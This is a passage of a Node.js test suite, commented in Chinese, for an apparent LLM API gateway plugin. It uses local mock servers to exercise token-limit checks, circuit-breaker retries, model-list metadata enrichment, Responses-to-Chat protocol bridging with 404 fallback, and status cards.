      input: [{ type: 'input_image', image_url: `data:image/png;base64,${'A'.repeat(60_000)}` }, { type: 'input_text', text: '看看这张图' }],
    }), 'utf8');
    const imgCheck = sanitize.estimateInputTokensLowerBound(hugeImgBuf, 2000);
    assert.strictEqual(imgCheck.exceeded, false, '图片 base64 严禁计入超长文本拦截');

    const borderlineCjk = Buffer.from(JSON.stringify({ input: '汉'.repeat(2500) }), 'utf8');
    assert.strictEqual(sanitize.estimateInputTokensLowerBound(borderlineCjk, 2000).exceeded, false, '保守下界不应误杀未超限文本');

    const hugeCjk = Buffer.from(JSON.stringify({ input: '汉'.repeat(5000) }), 'utf8');
    const hugeCheck = sanitize.estimateInputTokensLowerBound(hugeCjk, 2000);
    assert.strictEqual(hugeCheck.exceeded, true);
    assert.ok(hugeCheck.estimatedTokens > 2000);

    // 3. 网关端到端：全局共享冷却闸门（防止连累小请求撞墙）+ 防死循环 + 确定性 400 不重试 + 本地超限拦截
    let circuitUntil = 0;
    let hitsDuringCircuit = 0;
    let totalUpstreamHits = 0;
    const cbUpstream = http.createServer(async (req, res) => {
      const chunks = [];
      for await (const c of req) chunks.push(c);
      const raw = Buffer.concat(chunks).toString('utf8');
      if (req.method === 'GET' || !raw) {
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end('{"object":"list","data":[]}');
        return;
      }
      totalUpstreamHits += 1;
      const nowMs = Date.now();
      const parsed = JSON.parse(raw);
      if (parsed.input === 'always-circuit') {
        res.writeHead(400, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({
          error: {
            type: 'upstream_client_error_circuit_open',
            code: 'circuit.client_error',
            retry_after_seconds: 0.6,
            blocked_until: new Date(nowMs + 600).toISOString(),
          },
        }));
        return;
      }
      if (parsed.input === 'plain-400-too-long') {
        res.writeHead(400, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({
          error: {
            type: 'invalid_request_error',
            code: 'InvalidParameter',
            message: 'Range of input length should be [1, 1048576]',
          },
        }));
        return;
      }
      if (parsed.input === 'trigger-once' && circuitUntil === 0) {
        circuitUntil = nowMs + 650;
        res.writeHead(400, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({
          error: {
            type: 'upstream_client_error_circuit_open',
            code: 'circuit.client_error',
            retry_after_seconds: 0.65,
            blocked_until: new Date(circuitUntil).toISOString(),
          },
        }));
        return;
      }
      if (circuitUntil > 0 && nowMs < circuitUntil) {
        hitsDuringCircuit += 1;
        res.writeHead(400, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({
          error: {
            type: 'upstream_client_error_circuit_open',
            code: 'circuit.client_error',
            retry_after_seconds: Math.max(0.1, (circuitUntil - nowMs) / 1000),
          },
        }));
        return;
      }
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ ok: true, echo: parsed.input }));
    });
    await new Promise((r) => cbUpstream.listen(0, '127.0.0.1', r));
    const cbPort = cbUpstream.address().port;
    const gwCfg = baseConfig({
      baseUrl: `http://127.0.0.1:${cbPort}/v1`,
      retry: {
        maxRetries: 3,
        minDelayMs: 500,
        maxDelayMs: 10_000,
        emptyStreamRetries: 1,
        hintlessBackoff: false,
        hintlessBaseDelayMs: 1_000,
        circuitBreakerEnabled: true,
        circuitMaxRetries: 1,
        circuitPaddingMs: 120,
      },
      sanitize: { ...defaultCfg.sanitize, maxInputTokens: 2000 },
    });
    const gw = createGateway({ getConfig: () => gwCfg, log: () => {}, tunnel: stubTunnel(false) });
    await gw.listen([0]);
    const gwPort = gw.stats.port;
    try {
      // 3a. 请求 A 触发熔断，100ms 后发出的正常小请求 B 应在本地共享等待而不撞墙，冷却结束后双双 200
      const reqA = request(gwPort, { path: '/v1/responses', method: 'POST', body: { input: 'trigger-once' } });
      await new Promise((r) => setTimeout(r, 120));
      const snapOpen = gw.statusSnapshot();
      assert.strictEqual(snapOpen.circuitBreaker.open, true, '熔断期间快照应暴露 open=true');
      const reqB = request(gwPort, { path: '/v1/responses', method: 'POST', body: { input: 'small-innocent' } });
      const [resA, resB] = await Promise.all([reqA, reqB]);
      assert.strictEqual(resA.status, 200, `A 应在冷却后恢复: ${resA.text}`);
      assert.strictEqual(resB.status, 200, `B 应等待冷却结束而非撞墙: ${resB.text}`);
      assert.strictEqual(hitsDuringCircuit, 0, '熔断窗口内严禁向真实上游发撞墙请求');
      assert.ok(gw.statusSnapshot().counters.circuitWaits >= 2);
      assert.strictEqual(gw.statusSnapshot().counters.circuitRetries, 1);

      // 3b. 防死循环：持续熔断的请求最多重试 1 次即原样透传上游 JSON
      const beforeLoopHits = totalUpstreamHits;
      const resLoop = await request(gwPort, { path: '/v1/responses', method: 'POST', body: { input: 'always-circuit' } });
      assert.strictEqual(resLoop.status, 400);
      assert.strictEqual(JSON.parse(resLoop.text).error.code, 'circuit.client_error');
      assert.strictEqual(totalUpstreamHits - beforeLoopHits, 2, '最多 1 次初试 + 1 次冷却后重试，绝不死循环');
      // 等上一轮残余冷却自然结束
      await new Promise((r) => setTimeout(r, 800));

      // 3c. 确定性 400 超限（非熔断）：绝不重试，原样透传
      const beforePlainHits = totalUpstreamHits;
      const resPlain = await request(gwPort, { path: '/v1/responses', method: 'POST', body: { input: 'plain-400-too-long' } });
      assert.strictEqual(resPlain.status, 400);
      assert.strictEqual(JSON.parse(resPlain.text).error.code, 'InvalidParameter');
      assert.strictEqual(totalUpstreamHits - beforePlainHits, 1, '确定性 400 超限不应重试');

      // 3d. 本地超长输入保护：直接本地返 400 context_length_exceeded，上游零命中
      const beforeLocalHits = totalUpstreamHits;
      const resLocal = await request(gwPort, { path: '/v1/responses', method: 'POST', body: { input: '汉'.repeat(5000) } });
      assert.strictEqual(resLocal.status, 400);
      assert.strictEqual(JSON.parse(resLocal.text).error.code, 'context_length_exceeded');
      assert.strictEqual(totalUpstreamHits, beforeLocalHits, '本地拦截不应触达上游');
      assert.strictEqual(gw.statusSnapshot().counters.inputTooLongBlocked, 1);
    } finally {
      gw.close();
      cbUpstream.close();
    }

    // 4. 面板读写 maxInputTokens（自定义与填 0 关闭）
    const pDir = tempDir('max-input-panel');
    const v0 = admin.readPanel({ packageRoot: root, dataPath: pDir });
    assert.strictEqual(v0.maxInputTokens, 1_048_576);
    const s1 = admin.savePanel({ packageRoot: root, dataPath: pDir }, { maxInputTokens: '524288' });
    assert.strictEqual(s1.ok, true);
    assert.strictEqual(admin.readPanel({ packageRoot: root, dataPath: pDir }).maxInputTokens, 524_288);
    const s0 = admin.savePanel({ packageRoot: root, dataPath: pDir }, { maxInputTokens: '0' });
    assert.strictEqual(s0.ok, true);
    assert.strictEqual(admin.readPanel({ packageRoot: root, dataPath: pDir }).maxInputTokens, 0);
    const sBad = admin.savePanel({ packageRoot: root, dataPath: pDir }, { maxInputTokens: '50' });
    assert.strictEqual(sBad.ok, false);
  });

  await suite('0.24.0 适配：manifest、/v1/models 顶层元数据提升与 contextCards', async () => {
    const gatewayLib = require(path.join(root, 'lib/gateway.js'));
    const mf = JSON.parse(fs.readFileSync(path.join(root, 'manifest.json'), 'utf8'));
    assert.strictEqual(mf.version, '1.12.0');
    assert.ok(mf.description.includes('0.25.2'), 'description 应声明默认适配 PI-Desktop 0.25.2');
    assert.strictEqual(mf.engines && mf.engines.piDesktop, '>=0.24.0');
    assert.ok(mf.permissions.includes('ui.contextCards'));
    assert.strictEqual(mf.contributes.views[0].scope, 'global');
    const card = mf.contributes.contextCards[0];
    assert.strictEqual(card.id, 'zhixiaohang-guard-status');
    assert.strictEqual(card.onAction, 'open_config');
    assert.ok(card.title && card.title.en && card.title['zh-CN']);

    // enrichModelsListPayload：自动提升 model_info.display_name 与 context_window，保留 model_info，不盲目提升 max_tokens
    const rawModels = JSON.stringify({
      object: 'list',
      data: [
        { id: 'deepseek-flash', object: 'model', owned_by: 'octafuse', model_info: { display_name: 'DeepSeek flash', context_window: 1024000, max_tokens: 1024000 } },
        { id: 'custom-top', object: 'model', display_name: 'Keep Top', context_window: 128000, model_info: { display_name: 'Nested', context_window: 999999, max_output_tokens: 32768 } },
      ],
    });
    const enriched = JSON.parse(gatewayLib.enrichModelsListPayload(rawModels));
    assert.strictEqual(enriched.data[0].display_name, 'DeepSeek flash');
    assert.strictEqual(enriched.data[0].context_window, 1024000);
    assert.strictEqual(enriched.data[0].max_tokens, undefined, '不盲目提升可能等于窗口的 max_tokens');
    assert.strictEqual(enriched.data[0].model_info.display_name, 'DeepSeek flash');
    assert.strictEqual(enriched.data[1].display_name, 'Keep Top', '已有顶层 display_name 不被覆盖');
    assert.strictEqual(enriched.data[1].context_window, 128000, '已有顶层 context_window 不被覆盖');
    assert.strictEqual(enriched.data[1].max_output_tokens, 32768, '显式 max_output_tokens 可安全提升');
    // 端到端通过网关 GET /v1/models 验证顶层提升
    const upServer = http.createServer((req, res) => {
      res.writeHead(200, { 'content-type': 'application/json' });
      res.end(rawModels);
    });
    await new Promise((resolve) => upServer.listen(0, '127.0.0.1', resolve));
    const upPort = upServer.address().port;
    const cfg = baseConfig({ baseUrl: `http://127.0.0.1:${upPort}/v1` });
    const gw = gatewayLib.createGateway({
      getConfig: () => cfg,
      tunnel: stubTunnel(false),
      log: () => {},
    });
    await gw.listen([0]);
    try {
      const res = await request(gw.stats.port, { path: '/v1/models', method: 'GET' });
      assert.strictEqual(res.status, 200);
      const body = JSON.parse(res.text);
      assert.strictEqual(body.data[0].display_name, 'DeepSeek flash');
      assert.strictEqual(body.data[0].context_window, 1024000);
      assert.strictEqual(body.data[0].max_tokens, undefined);
      assert.strictEqual(body.data[1].max_output_tokens, 32768);
    } finally {
      gw.close();
      upServer.close();
    }
    // main.js 导出 onContextCardItems / onContextCardAction 并严格满足 0.24.0 契约
    const mainMod = require(path.join(root, 'main.js'));
    assert.strictEqual(typeof mainMod.onContextCardItems, 'function');
    assert.strictEqual(typeof mainMod.onContextCardAction, 'function');
    assert.deepStrictEqual(mainMod.onContextCardItems({ id: 'other', sessionId: 's1', locale: 'zh-CN' }), []);
    const zhRows = mainMod.onContextCardItems({ id: 'zhixiaohang-guard-status', sessionId: 's1', locale: 'zh-CN' });
    const enRows = mainMod.onContextCardItems({ id: 'zhixiaohang-guard-status', sessionId: 's1', locale: 'en' });
    assert.ok(Array.isArray(zhRows) && zhRows.length >= 1);
    assert.ok(Array.isArray(enRows) && enRows.length >= 1);
    for (const row of [...zhRows, ...enRows]) {
      assert.ok(/^[A-Za-z0-9][A-Za-z0-9._:-]{0,127}$/.test(row.id));
      assert.ok(typeof row.title === 'string' && row.title.trim().length > 0 && Buffer.byteLength(row.title, 'utf8') <= 256);
      if ('detail' in row) assert.ok(typeof row.detail === 'string' && Buffer.byteLength(row.detail, 'utf8') <= 1024);
      if ('status' in row) assert.ok(['running', 'completed', 'failed', 'idle'].includes(row.status));
      if ('onSelect' in row) assert.ok(/^[A-Za-z][A-Za-z0-9_-]{0,63}$/.test(row.onSelect));
    }
  });

  await suite('0.25.2 适配：/v1/models 动态窗口探测（max_model_len / meta.n_ctx）对齐', async () => {
    const gatewayLib = require(path.join(root, 'lib/gateway.js'));
    const rawModels = JSON.stringify({
      object: 'list',
      data: [
        { id: 'info-max-model-len', object: 'model', model_info: { display_name: 'Info MML', max_model_len: 131072, max_tokens: 131072 } },
        { id: 'top-meta-n-ctx', object: 'model', meta: { n_ctx: 262144 } },
        { id: 'info-meta-n-ctx', object: 'model', model_info: { meta: { n_ctx: 32768 } } },
        { id: 'context-window-only', object: 'model', context_window: 65536, model_info: { display_name: 'CW' } },
        { id: 'keep-max-model-len', object: 'model', context_window: 200000, max_model_len: 4096, model_info: {} },
        { id: 'top-max-model-len', object: 'model', max_model_len: 8192 },
        { id: 'max-tokens-guard', object: 'model', model_info: { max_tokens: 1024000, display_name: 'Guard' } },
        { id: 'invalid-window', object: 'model', context_window: 0, max_model_len: -1, model_info: { context_window: 12345 } },
      ],
    });
    const enriched = JSON.parse(gatewayLib.enrichModelsListPayload(rawModels));
    const byId = (id) => enriched.data.find((m) => m.id === id);

    const infoModelLen = byId('info-max-model-len');
    assert.strictEqual(infoModelLen.context_window, 131072, 'model_info.max_model_len 应提升为顶层 context_window');
    assert.strictEqual(infoModelLen.max_model_len, 131072, '应补齐顶层 max_model_len');
    assert.strictEqual(infoModelLen.max_output_tokens, undefined, '绝不把 model_info.max_tokens 误提升为 max_output_tokens');
    assert.deepStrictEqual(infoModelLen.model_info, { display_name: 'Info MML', max_model_len: 131072, max_tokens: 131072 }, '原 model_info 必须保持不变');

    const topMeta = byId('top-meta-n-ctx');
    assert.strictEqual(topMeta.context_window, 262144, '顶层 meta.n_ctx 应提升为 context_window');
    assert.strictEqual(topMeta.max_model_len, 262144, '顶层 meta.n_ctx 应补齐 max_model_len');

    const infoMeta = byId('info-meta-n-ctx');
    assert.strictEqual(infoMeta.context_window, 32768, 'model_info.meta.n_ctx 应提升为 context_window');
    assert.strictEqual(infoMeta.max_model_len, 32768, 'model_info.meta.n_ctx 应补齐 max_model_len');
    assert.deepStrictEqual(infoMeta.model_info, { meta: { n_ctx: 32768 } }, '原 model_info 必须保持不变');

    const hasWindow = byId('context-window-only');
    assert.strictEqual(hasWindow.context_window, 65536, '已有顶层 context_window 不被覆盖');
    assert.strictEqual(hasWindow.max_model_len, 65536, '已有 context_window 应自动补齐 max_model_len');

    const keepMml = byId('keep-max-model-len');
    assert.strictEqual(keepMml.context_window, 200000, '已有顶层 context_window 不被覆盖');
    assert.strictEqual(keepMml.max_model_len, 4096, '已有顶层 max_model_len 不被覆盖');

    const topMml = byId('top-max-model-len');
    assert.strictEqual(topMml.max_model_len, 8192, '已有顶层 max_model_len 不被覆盖');
    assert.strictEqual(topMml.context_window, 8192, '已有顶层 max_model_len 应自动补齐 context_window');

    const guard = byId('max-tokens-guard');
    assert.strictEqual(guard.context_window, undefined, '仅 model_info.max_tokens 不得当作窗口提升');
    assert.strictEqual(guard.max_model_len, undefined, '仅 model_info.max_tokens 不得当作 max_model_len 提升');
    assert.strictEqual(guard.max_output_tokens, undefined, '绝不把 model_info.max_tokens 误提升为 max_output_tokens');
    assert.strictEqual(guard.display_name, 'Guard', 'display_name 仍正常提升');
    assert.deepStrictEqual(guard.model_info, { max_tokens: 1024000, display_name: 'Guard' }, '原 model_info 必须保持不变');

    const invalid = byId('invalid-window');
    assert.strictEqual(invalid.context_window, 12345, '无效顶层窗口（0）应被忽略并采用 model_info 有效值');
    assert.strictEqual(invalid.max_model_len, 12345, '无效顶层 max_model_len（负数）应被替换为有效值');

    const untouched = JSON.stringify({ object: 'list', data: [{ id: 'plain', object: 'model' }] });
    assert.strictEqual(gatewayLib.enrichModelsListPayload(untouched), untouched, '无需提升时应原样返回文本');
    assert.strictEqual(gatewayLib.enrichModelsListPayload('{bad json'), '{bad json', '非法 JSON 原样返回');
  });

  await suite('Responses <-> Chat 零硬编码自动桥接、404 回退缓存与提示通知', async () => {
    const compat = require(path.join(root, 'lib/responses-compat.js'));
    const gatewayLib = require(path.join(root, 'lib/gateway.js'));
    const mainMod = require(path.join(root, 'main.js'));

    // 1. parseModelsInbound 零硬编码提取能力表
    const sampleModelsJson = JSON.stringify({
      object: 'list',
      data: [
        {
          id: 'deepseek-v4',
          object: 'model',
          model_info: {
            display_name: 'DeepSeek V4',
            context_window: 128000,
            inbound: [
              { protocol: 'openai', operation: 'responses' },
              { protocol: 'openai', operation: 'chat' },
            ],
          },
        },
        {
          id: 'minimax-m4',
          object: 'model',
          model_info: {
            display_name: 'MiniMax M4',
            context_window: 204800,
            inbound: [
              { protocol: 'openai', operation: 'chat' },
              { protocol: 'anthropic', operation: 'messages' },
            ],
          },
        },
        { id: 'legacy-no-inbound', object: 'model' },
      ],
    });
    const caps = compat.parseModelsInbound(sampleModelsJson);
    assert.strictEqual(caps.length, 2);
    assert.deepStrictEqual(caps[0], { id: 'deepseek-v4', responses: true, chat: true, messages: false });
    assert.deepStrictEqual(caps[1], { id: 'minimax-m4', responses: false, chat: true, messages: true });

    // 2. isNoRouteResponse 精确识别 no_route，放行 model_not_found
    assert.strictEqual(compat.isNoRouteResponse(404, '{"error":"No available route","code":"gateway.no_route"}'), true);
    assert.strictEqual(compat.isNoRouteResponse(405, '{"error":"Method Not Allowed"}'), true);
    assert.strictEqual(compat.isNoRouteResponse(501, '{"error":"Not Implemented"}'), true);
    assert.strictEqual(compat.isNoRouteResponse(404, '{"error":{"code":"model_not_found","message":"Model \'bad-model\' not found"}}'), false);
    assert.strictEqual(compat.isNoRouteResponse(400, '{"error":"No available route"}'), false);

    // 3. convertResponsesRequestToChat：developer/multimodal/reasoning/tools/过滤 reasoning_effort='none'
    const chatReq = compat.convertResponsesRequestToChat({
      model: 'minimax-m4',
      instructions: 'Be concise.',
      stream: true,
      max_output_tokens: 1024,
      reasoning: { effort: 'none' },
      tools: [{ type: 'function', name: 'get_time', description: 'Get current time', parameters: { type: 'object', properties: {} } }],
      input: [
        { type: 'message', role: 'user', content: [{ type: 'input_text', text: 'check' }, { type: 'input_image', image_url: 'data:image/png;base64,AA==' }] },
        { type: 'reasoning', summary: [{ type: 'summary_text', text: 'thinking step' }] },
        { type: 'function_call', call_id: 'call_1', name: 'get_time', arguments: '{}' },
        { type: 'function_call_output', call_id: 'call_1', output: '12:00' },
      ],
    });
    assert.strictEqual(chatReq.model, 'minimax-m4');
    assert.strictEqual(chatReq.stream, true);
    assert.deepStrictEqual(chatReq.stream_options, { include_usage: true });
    assert.strictEqual(chatReq.max_tokens, 1024);
    assert.strictEqual(chatReq.reasoning_effort, undefined, 'reasoning_effort=none 必须过滤以避免 400005');
    assert.strictEqual(chatReq.messages[0].role, 'system');
    assert.strictEqual(chatReq.messages[1].role, 'user');
    assert.ok(Array.isArray(chatReq.messages[1].content) && chatReq.messages[1].content[1].type === 'image_url');
    assert.strictEqual(chatReq.messages[2].role, 'assistant');
    assert.strictEqual(chatReq.messages[2].reasoning_content, 'thinking step');
    assert.strictEqual(chatReq.messages[2].tool_calls[0].id, 'call_1');
    assert.strictEqual(chatReq.messages[3].role, 'tool');
    assert.strictEqual(chatReq.messages[3].tool_call_id, 'call_1');

    const chatReqEffort = compat.convertResponsesRequestToChat({
      model: 'minimax-m4',
      input: 'hi',
      reasoning: { effort: 'xhigh' },
    });
    assert.strictEqual(chatReqEffort.reasoning_effort, 'xhigh');

    // 4. 端到端网关测试：/v1/models 自动发现 + 流式/非流式桥接 + 未知新模型 404 自动回退与缓存 + model_not_found 不误回退
    const hits = [];
    let futureSupportsResponses = false;
    const upServer = http.createServer((req, res) => {
      const chunks = [];
      req.on('data', (c) => chunks.push(c));
      req.on('end', () => {
        const raw = Buffer.concat(chunks).toString('utf8');
        if (req.method === 'POST') hits.push({ method: req.method, url: req.url, body: raw });
        if (req.method === 'GET' && req.url === '/v1/models') {
          const data = JSON.parse(sampleModelsJson);
          if (futureSupportsResponses) {
            data.data.push({
              id: 'future-brand-new-m9',
              object: 'model',
              model_info: {
                inbound: [
                  { protocol: 'openai', operation: 'responses' },
                  { protocol: 'openai', operation: 'chat' },
                ],
              },
            });
          }
          res.writeHead(200, { 'content-type': 'application/json' });
          res.end(JSON.stringify(data));
          return;
        }
        const parsed = raw ? JSON.parse(raw) : {};
        if (req.url === '/v1/responses') {
          if (parsed.model === 'deepseek-v4' || (parsed.model === 'future-brand-new-m9' && futureSupportsResponses)) {
            res.writeHead(200, { 'content-type': 'application/json' });
            res.end(JSON.stringify({ id: 'resp_native', object: 'response', status: 'completed', model: parsed.model, output: [] }));
            return;
          }
          if (parsed.model === 'typo-xyz') {
            res.writeHead(404, { 'content-type': 'application/json' });
            res.end(JSON.stringify({ error: { code: 'model_not_found', message: "Model 'typo-xyz' not found" } }));
            return;
          }
          res.writeHead(404, { 'content-type': 'application/json' });
          res.end(JSON.stringify({ error: 'No available route', code: 'gateway.no_route' }));
          return;
        }
        if (req.url === '/v1/chat/completions') {
          if (parsed.stream) {
            res.writeHead(200, { 'content-type': 'text/event-stream; charset=utf-8' });
            res.write(`data: ${JSON.stringify({ id: 'chatcmpl_s1', created: 1700000000, model: parsed.model, choices: [{ index: 0, delta: { role: 'assistant', reasoning_content: 'plan ' } }] })}\n\n`);
            res.write(`data: ${JSON.stringify({ id: 'chatcmpl_s1', created: 1700000000, model: parsed.model, choices: [{ index: 0, delta: { content: 'hello ' } }] })}\n\n`);
            res.write(`data: ${JSON.stringify({ id: 'chatcmpl_s1', created: 1700000000, model: parsed.model, choices: [{ index: 0, delta: { content: 'world', tool_calls: [{ index: 0, id: 'call_abc', type: 'function', function: { name: 'lookup', arguments: '{"q":"ok"}' } }] }, finish_reason: 'tool_calls' }] })}\n\n`);
            res.write(`data: ${JSON.stringify({ id: 'chatcmpl_s1', created: 1700000000, model: parsed.model, choices: [], usage: { prompt_tokens: 100, completion_tokens: 25, total_tokens: 125, prompt_tokens_details: { cached_tokens: 40 }, completion_tokens_details: { reasoning_tokens: 8 } } })}\n\n`);
            res.write('data: [DONE]\n\n');
            res.end();
            return;
          }
          res.writeHead(200, { 'content-type': 'application/json' });
          res.end(JSON.stringify({
            id: 'chatcmpl_ns1',
            created: 1700000001,
            model: parsed.model,
            choices: [{ index: 0, finish_reason: 'stop', message: { role: 'assistant', reasoning_content: 'r1', content: 'ok-from-chat' } }],
            usage: { prompt_tokens: 10, completion_tokens: 5, total_tokens: 15, prompt_tokens_details: { cached_tokens: 2 }, completion_tokens_details: { reasoning_tokens: 1 } },
          }));
          return;
        }
        res.writeHead(404);
        res.end('{}');
      });
    });
    await new Promise((resolve) => upServer.listen(0, '127.0.0.1', resolve));
    const upPort = upServer.address().port;
    const cfg = baseConfig({ baseUrl: `http://127.0.0.1:${upPort}/v1` });
    const bridgeEvents = [];
    const gw = gatewayLib.createGateway({
      getConfig: () => cfg,
      tunnel: stubTunnel(false),
      log: () => {},
      onProtocolBridge: (ev) => bridgeEvents.push(ev),
    });
    await gw.listen([0]);
    try {
      // Step A: GET /v1/models 主动学习能力表
      const modelsRes = await request(gw.stats.port, { path: '/v1/models', method: 'GET' });
      assert.strictEqual(modelsRes.status, 200);

      // Step B: deepseek-v4 支持 responses -> 直连 /v1/responses，不桥接
      const nativeRes = await request(gw.stats.port, {
        path: '/v1/responses',
        method: 'POST',
        body: JSON.stringify({ model: 'deepseek-v4', input: 'hi' }),
      });
      assert.strictEqual(nativeRes.status, 200);
      assert.strictEqual(JSON.parse(nativeRes.text).id, 'resp_native');
      assert.strictEqual(nativeRes.headers['x-zxh-protocol-bridge'], undefined);
      assert.strictEqual(bridgeEvents.length, 0);

      // Step C: minimax-m4 已知仅支持 chat -> 零 404 直接桥接（非流式）
      hits.length = 0;
      const bridgedNs = await request(gw.stats.port, {
        path: '/v1/responses',
        method: 'POST',
        body: JSON.stringify({ model: 'minimax-m4', input: 'hello', reasoning: { effort: 'none' } }),
      });
      assert.strictEqual(bridgedNs.status, 200);
      assert.strictEqual(bridgedNs.headers['x-zxh-protocol-bridge'], 'responses->chat');
      assert.strictEqual(bridgedNs.headers['x-zxh-bridge-reason'], 'models_inbound');
      assert.strictEqual(hits.length, 1, '已通过 /v1/models 发现，不应白打一次 /v1/responses 404');
      assert.strictEqual(hits[0].url, '/v1/chat/completions');
      const nsBody = JSON.parse(bridgedNs.text);
      assert.strictEqual(nsBody.object, 'response');
      assert.strictEqual(nsBody.output_text, 'ok-from-chat');
      assert.strictEqual(nsBody.usage.input_tokens_details.cached_tokens, 2);
      assert.strictEqual(nsBody.usage.output_tokens_details.reasoning_tokens, 1);
      assert.strictEqual(bridgeEvents.length, 1);
      assert.strictEqual(bridgeEvents[0].reason, 'models_inbound');

      // Step D: minimax-m4 流式 SSE 桥接（含思考链 + 正文 + 工具调用 + usage）
      const bridgedSse = await request(gw.stats.port, {
        path: '/v1/responses',
        method: 'POST',
        body: JSON.stringify({ model: 'minimax-m4', input: 'stream please', stream: true }),
      });
      assert.strictEqual(bridgedSse.status, 200);
      assert.strictEqual(bridgedSse.headers['x-zxh-protocol-bridge'], 'responses->chat');
      assert.ok(bridgedSse.text.includes('event: response.created'));
      assert.ok(bridgedSse.text.includes('event: response.reasoning_summary_text.delta'));
      assert.ok(bridgedSse.text.includes('event: response.output_text.delta'));
      assert.ok(bridgedSse.text.includes('event: response.function_call_arguments.done'));
      assert.ok(bridgedSse.text.includes('event: response.completed'));
      assert.ok(bridgedSse.text.includes('"cached_tokens":40'));
      assert.ok(bridgedSse.text.includes('"reasoning_tokens":8'));

      // Step E: 未来全新模型未刷新 /v1/models -> 首请求命中 404 no_route 后自动回退并缓存
      hits.length = 0;
      const fallback1 = await request(gw.stats.port, {
        path: '/v1/responses',
        method: 'POST',
        body: JSON.stringify({ model: 'future-brand-new-m9', input: 'hi future' }),
      });
      assert.strictEqual(fallback1.status, 200);
      assert.strictEqual(fallback1.headers['x-zxh-bridge-reason'], 'fallback_404');
      assert.deepStrictEqual(hits.map((h) => h.url), ['/v1/responses', '/v1/chat/completions']);
      assert.strictEqual(bridgeEvents[bridgeEvents.length - 1].reason, 'fallback_404');
      assert.strictEqual(bridgeEvents[bridgeEvents.length - 1].upstreamStatus, 404);

      // 第二次请求同一个新模型 -> 命中缓存直走 chat，不再打 404
      hits.length = 0;
      const fallback2 = await request(gw.stats.port, {
        path: '/v1/responses',
        method: 'POST',
        body: JSON.stringify({ model: 'future-brand-new-m9', input: 'hi again' }),
      });
      assert.strictEqual(fallback2.status, 200);
      assert.strictEqual(fallback2.headers['x-zxh-bridge-reason'], 'cached_no_route');
      assert.deepStrictEqual(hits.map((h) => h.url), ['/v1/chat/completions']);

      // 后续学校为该模型开通 responses 后，刷新 /v1/models 自动恢复直连 /v1/responses
      futureSupportsResponses = true;
      await request(gw.stats.port, { path: '/v1/models', method: 'GET' });
      hits.length = 0;
      const recovered = await request(gw.stats.port, {
        path: '/v1/responses',
        method: 'POST',
        body: JSON.stringify({ model: 'future-brand-new-m9', input: 'now native' }),
      });
      assert.strictEqual(recovered.status, 200);
      assert.strictEqual(JSON.parse(recovered.text).id, 'resp_native');
      assert.deepStrictEqual(hits.map((h) => h.url), ['/v1/responses']);

      // Step F: model_not_found 404 不得误触发回退
      hits.length = 0;
      const badModelRes = await request(gw.stats.port, {
        path: '/v1/responses',
        method: 'POST',
        body: JSON.stringify({ model: 'typo-xyz', input: 'bad' }),
      });
      assert.strictEqual(badModelRes.status, 404);
      assert.deepStrictEqual(hits.map((h) => h.url), ['/v1/responses']);

      // Step G: statusSnapshot 与 contextCards 展示协议桥接提示
      const snap = gw.statusSnapshot();
      assert.ok(snap.counters.responsesBridged >= 4);
      assert.strictEqual(snap.counters.responsesFallbacks, 1);
      assert.ok(snap.protocolBridge.bridgedModels.some((m) => m.id === 'minimax-m4'));

      const prevGw = mainMod._internals.gateway;
      mainMod._internals.setGateway(gw);
      try {
        const cardRows = mainMod.onContextCardItems({ id: 'zhixiaohang-guard-status', sessionId: 's1', locale: 'zh-CN' });
        const bridgeRow = cardRows.find((r) => r.id === 'protocol-bridge');
        assert.ok(bridgeRow, '发生协议桥接后会话上下文浮卡应包含 protocol-bridge 行');
        assert.ok(bridgeRow.detail.includes('minimax-m4') && bridgeRow.detail.includes('404 回退'));
      } finally {
        mainMod._internals.setGateway(prevGw);
      }

      // Step H: main.js 桥接 Toast 提示与冷却防刷屏校验
      mainMod._internals.resetBridgeToastCooldown();
      const t0 = 1_700_000_000_000;
      assert.strictEqual(mainMod._internals.notifyProtocolBridge({ model: 'minimax-m4', reason: 'models_inbound' }, { now: t0, cooldownMs: 60_000 }), true);
      assert.strictEqual(mainMod._internals.notifyProtocolBridge({ model: 'minimax-m4', reason: 'models_inbound' }, { now: t0 + 10_000, cooldownMs: 60_000 }), false, '冷却期内同模型不重复弹 toast');
      assert.strictEqual(mainMod._internals.notifyProtocolBridge({ model: 'minimax-m4', reason: 'fallback_404', upstreamStatus: 404 }, { now: t0 + 15_000, cooldownMs: 60_000 }), true, '运行时首次 404 回退应立即弹出 warning 提示');
      assert.strictEqual(mainMod._internals.notifyProtocolBridge({ model: 'minimax-m4', reason: 'fallback_404', upstreamStatus: 404 }, { now: t0 + 20_000, cooldownMs: 60_000 }), false, '冷却期内 404 回退不刷屏');
      assert.strictEqual(mainMod._internals.notifyProtocolBridge({ model: 'glm-5.4', reason: 'models_inbound' }, { now: t0 + 20_000, cooldownMs: 60_000 }), true, '切换到新模型应立即提示');
      assert.strictEqual(mainMod._internals.notifyProtocolBridge({ model: 'minimax-m4', reason: 'models_inbound' }, { now: t0 + 80_000, cooldownMs: 60_000 }), true, '冷却过期后允许再次提示');
      assert.ok(mainMod._internals.formatBridgeToastMessage({ model: 'minimax-m4', reason: 'fallback_404', upstreamStatus: 404 }).includes('自动回退并桥接'));
      assert.ok(mainMod._internals.formatBridgeToastMessage({ model: 'minimax-m4', reason: 'models_inbound' }).includes('兼容桥接'));
      mainMod._internals.resetBridgeToastCooldown();
    } finally {
      gw.close();
      upServer.close();
    }
  });

  await suite('多后端 API Key 配置与面板管理（优先级/脱敏/保留原 Key/单 Key 兼容/directFirst）', async () => {
    const configAdmin = require(path.join(root, 'lib/config-admin.js'));
    const { normalizeApiKeys, getActiveApiKeys, maskApiKey } = require(path.join(root, 'lib/config.js'));
    const dataDir = tempDir('api-pool-admin');
    const pkgDir = tempDir('api-pool-pkg');

    // 1. 旧版单 apiKey 向后兼容
    fs.writeFileSync(path.join(dataDir, 'config.json'), JSON.stringify({
      studentId: '20240001',
      password: 'vpn-secret-password',
      apiKey: 'demo-legacy-single-001',
    }, null, 2));
    const legacyCfg = loadConfig({ packageRoot: pkgDir, dataPath: dataDir, logger: () => {} });
    assert.strictEqual(legacyCfg.tunnel.directFirst, true, 'tunnel.directFirst 默认应为 true');
